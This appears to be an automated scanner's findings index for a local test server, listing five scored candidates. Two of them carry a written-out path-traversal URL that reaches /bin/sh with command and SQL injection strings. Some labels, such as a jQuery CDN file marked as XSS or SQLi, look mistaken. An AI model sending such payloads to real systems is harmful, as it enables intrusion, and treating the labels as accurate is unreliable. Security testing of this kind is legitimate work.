# Offline Findings
- target: http://127.0.0.1:57752
- count: 5

- [cand-0004-http-127-0-0-1-57752-cgi-bin-252e-252e-252e-252e](cand-0004-http-127-0-0-1-57752-cgi-bin-252e-252e-252e-252e/summary.md) XSS score=0.835 surface=http://127.0.0.1:57752/cgi-bin/%252e%252e/%252e%252e/%252e%252e/%252e%252e/bin/sh?q=echo+Content-Type%3A+text%2Fplain%3B+echo%3B+echo+SAGE_CVE41773%3B+id&q=%27+OR+%271%27%3D%271&id=1%27
- [cand-0005-http-127-0-0-1-57752-cgi-bin-252e-252e-252e-252e](cand-0005-http-127-0-0-1-57752-cgi-bin-252e-252e-252e-252e/summary.md) XSS score=0.795 surface=http://127.0.0.1:57752/cgi-bin/%252e%252e/%252e%252e/%252e%252e/%252e%252e/bin/sh?q=echo+Content-Type%3A+text%2Fplain%3B+echo%3B+echo+SAGE_CVE41773%3B+id&q=%27+OR+%271%27%3D%271&id=1%27
- [cand-0001-https-code-jquery-com-jquery-3-5-1-slim-min-js](cand-0001-https-code-jquery-com-jquery-3-5-1-slim-min-js/summary.md) XSS score=0.698 surface=https://code.jquery.com/jquery-3.5.1.slim.min.js
- [cand-0002-https-code-jquery-com-jquery-3-5-1-slim-min-js](cand-0002-https-code-jquery-com-jquery-3-5-1-slim-min-js/summary.md) SQLi score=0.698 surface=https://code.jquery.com/jquery-3.5.1.slim.min.js
- [cand-0003-http-127-0-0-1-57752](cand-0003-http-127-0-0-1-57752/summary.md) Other score=0.82 surface=http://127.0.0.1:57752